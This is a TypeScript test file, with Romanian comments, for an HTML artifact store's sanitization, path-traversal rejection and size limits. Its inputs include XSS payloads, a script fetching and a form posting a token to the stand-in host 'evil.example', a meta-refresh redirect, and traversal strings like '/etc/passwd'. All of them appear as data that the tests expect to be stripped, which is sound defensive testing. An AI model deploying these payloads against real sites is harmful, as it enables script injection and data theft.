#!/usr/bin/env bun
/** Artefacte: creare din text/markdown/html, sanitizare, traversal, limite. */
import { existsSync, mkdtempSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import {
  ARTIFACT_HTML_MAX_BYTES, ARTIFACT_TITLE_MAX, ArtifactsStore,
} from "../src/artifacts.ts";

const dataDir = mkdtempSync(join(tmpdir(), "meow-artifacts-"));
const store = new ArtifactsStore(dataDir);

let passed = 0, failed = 0;
const check = (name: string, cond: boolean, detail = "") => {
  if (cond) { passed++; console.log(`  ✓ ${name}`); }
  else { failed++; console.log(`  ✗ ${name} ${detail}`); }
};
const throws = (fn: () => unknown): boolean => {
  try { fn(); return false; } catch { return true; }
};

// 1. Creare din text simplu: escape HTML + împachetare aur-pe-negru
const metaText = store.create({
  title: "Notă <b>test</b>",
  text: "Salut <script>alert(1)</script> & \"ghilimele\"\n\nAl doilea paragraf.",
  kind: "note",
});
check("metadate complete", !!metaText.id && metaText.kind === "note"
  && !!metaText.created_at && metaText.size > 0);
check("fișiere pe disc (html+json)",
  existsSync(join(dataDir, "artifacts", `${metaText.id}.html`))
  && existsSync(join(dataDir, "artifacts", `${metaText.id}.json`)));
const artText = store.get(metaText.id);
check("get întoarce document complet", !!artText
  && artText.html.startsWith("<!DOCTYPE html>")
  && artText.html.includes("#d4af37") && artText.html.includes("#050505"));
check("textul e escap-at, nu executabil", !!artText
  && artText.html.includes("&lt;script&gt;alert(1)&lt;/script&gt;")
  && !artText.html.includes("<script>alert(1)"));
check("titlul e escap-at în document", !!artText
  && artText.html.includes("Notă &lt;b&gt;test&lt;/b&gt;")
  && !artText.html.includes("<b>test</b>"));
check("size = octeții documentului", !!artText
  && metaText.size === new TextEncoder().encode(artText.html).length);
check("CSP restrictiv în document", !!artText
  && artText.html.includes("Content-Security-Policy")
  && artText.html.includes("default-src 'none'"));

// 2. Markdown minimal: formatare aplicată, HTML brut escap-at
const metaMd = store.create({
  title: "Raport",
  markdown: "# Secțiune\n\nText **important** și `cod`.\n\n- unu\n- doi\n\n"
    + "[link](https://example.com) și <img src=x onerror=alert(1)>",
});
const artMd = store.get(metaMd.id);
check("markdown: titlu/bold/code/listă/link", !!artMd
  && artMd.html.includes("<h2>Secțiune</h2>")
  && artMd.html.includes("<strong>important</strong>")
  && artMd.html.includes("<code>cod</code>")
  && artMd.html.includes("<li>unu</li>")
  && artMd.html.includes('<a href="https://example.com"'));
check("markdown: HTML brut escap-at", !!artMd
  && artMd.html.includes("&lt;img")
  && !artMd.html.includes("<img src=x"));

// 3. HTML: sanitizare script/iframe/object/embed/form, on*, javascript:
const metaHtml = store.create({
  title: "Card generat",
  kind: "card",
  html: `<div class="card" onclick="steal()">
    <h2>Stare</h2><p style="color:#d4af37">Totul bine</p>
    <script>fetch('https://evil.example')</script>
    <iframe src="https://evil.example"></iframe>
    <object data="x.swf"></object><embed src="x.swf">
    <form action="https://evil.example"><input name="token"></form>
    <img src="x" onerror="alert(1)">
    <a href="javascript:alert(1)">click</a>
    <a href='JaVaScRiPt:alert(2)'>click2</a>
    <a href=https://example.com>ok</a>
  </div>`,
});
const artHtml = store.get(metaHtml.id);
check("html: conținutul bun rămâne", !!artHtml
  && artHtml.html.includes("<h2>Stare</h2>")
  && artHtml.html.includes("Totul bine")
  && artHtml.html.includes("https://example.com"));
check("html: script/iframe/object/embed/form scoase", !!artHtml
  && !/<script/i.test(artHtml.html)
  && !/<iframe/i.test(artHtml.html)
  && !/<object/i.test(artHtml.html)
  && !/<embed/i.test(artHtml.html)
  && !/<form/i.test(artHtml.html)
  && !artHtml.html.includes("evil.example"));
check("html: handler-e on* scoase", !!artHtml
  && !artHtml.html.includes("onerror")
  && !artHtml.html.includes("onclick"));
check("html: javascript: URL neutralizat", !!artHtml
  && !/javascript:/i.test(artHtml.html)
  && artHtml.html.includes('href="#"'));

// Document HTML complet primit: rămâne doar body-ul, shell-ul e al nostru
const metaDoc = store.create({
  title: "Pagină",
  kind: "page",
  html: `<!DOCTYPE html><html><head><title>Alt titlu</title>`
    + `<meta http-equiv="refresh" content="0;url=https://evil.example"></head>`
    + `<body><p>Corp</p><script>alert(1)</script></body></html>`,
});
const artDoc = store.get(metaDoc.id);
check("document complet redus la body + shell propriu", !!artDoc
  && artDoc.html.includes("<p>Corp</p>")
  && !artDoc.html.includes("evil.example")
  && !artDoc.html.includes("Alt titlu")
  && artDoc.html.includes("<title>Pagină</title>"));

// 4. list/get + persistență între instanțe
await Bun.sleep(5);
const metaLast = store.create({ title: "Ultimul", text: "proaspăt" });
const listed = store.list();
check("list: toate artefactele, cel mai nou primul",
  listed.length === 5 && listed[0]!.id === metaLast.id
  && listed.every((m) => m.id && m.title && m.kind && m.created_at && m.size > 0));
check("list: fără html în metadate",
  listed.every((m) => !("html" in m)));
const reopened = new ArtifactsStore(dataDir);
check("persistență: instanță nouă vede artefactele",
  reopened.list().length === 5 && reopened.get(metaText.id)?.title === metaText.title);
check("get id inexistent (format valid) = null",
  store.get("0123456789ab") === null);

// 5. Path traversal respins
for (const evil of ["../features", "..%2f..%2ffeatures", "/etc/passwd",
                    "..", `${metaText.id}/../x`, `${metaText.id}.html`, ""]) {
  check(`traversal respins: ${JSON.stringify(evil)}`,
    store.get(evil) === null && store.delete(evil) === false);
}
check("artefactul real neatins după traversal", store.get(metaText.id) !== null);

// 6. Limite: mărime, titlu, conținut lipsă
check("html peste 256KB respins", throws(() => store.create({
  title: "Mare", html: `<p>${"x".repeat(ARTIFACT_HTML_MAX_BYTES)}</p>`,
})));
check("text peste 256KB respins", throws(() => store.create({
  title: "Mare", text: "x".repeat(ARTIFACT_HTML_MAX_BYTES + 1),
})));
check("la limită (sub 256KB cu shell) acceptat", (() => {
  const m = store.create({ title: "Fix", text: "x".repeat(ARTIFACT_HTML_MAX_BYTES - 4096) });
  return m.size <= ARTIFACT_HTML_MAX_BYTES;
})());
const metaLongTitle = store.create({ title: "T".repeat(500), text: "corp" });
check("titlu trunchiat la maxim", metaLongTitle.title.length === ARTIFACT_TITLE_MAX);
check("titlu gol respins", throws(() => store.create({ title: "  ", text: "corp" })));
check("fără conținut respins", throws(() => store.create({ title: "Gol" })));
check("conținut gol respins", throws(() => store.create({ title: "Gol", text: "   " })));
check("html doar script = gol după sanitizare, respins",
  throws(() => store.create({ title: "Gol", html: "<script>alert(1)</script>" })));
check("kind necunoscut -> card",
  store.create({ title: "Kind", text: "corp", kind: "ceva" }).kind === "card");

// 7. delete
check("delete existent = true", store.delete(metaMd.id) === true);
check("după delete: get null, list mai scurt, fișiere gone",
  store.get(metaMd.id) === null
  && !store.list().some((m) => m.id === metaMd.id)
  && !existsSync(join(dataDir, "artifacts", `${metaMd.id}.html`))
  && !existsSync(join(dataDir, "artifacts", `${metaMd.id}.json`)));
check("delete din nou = false", store.delete(metaMd.id) === false);

console.log(`\nartifacts: ${passed}/${passed + failed}`);
process.exit(failed ? 1 : 0);
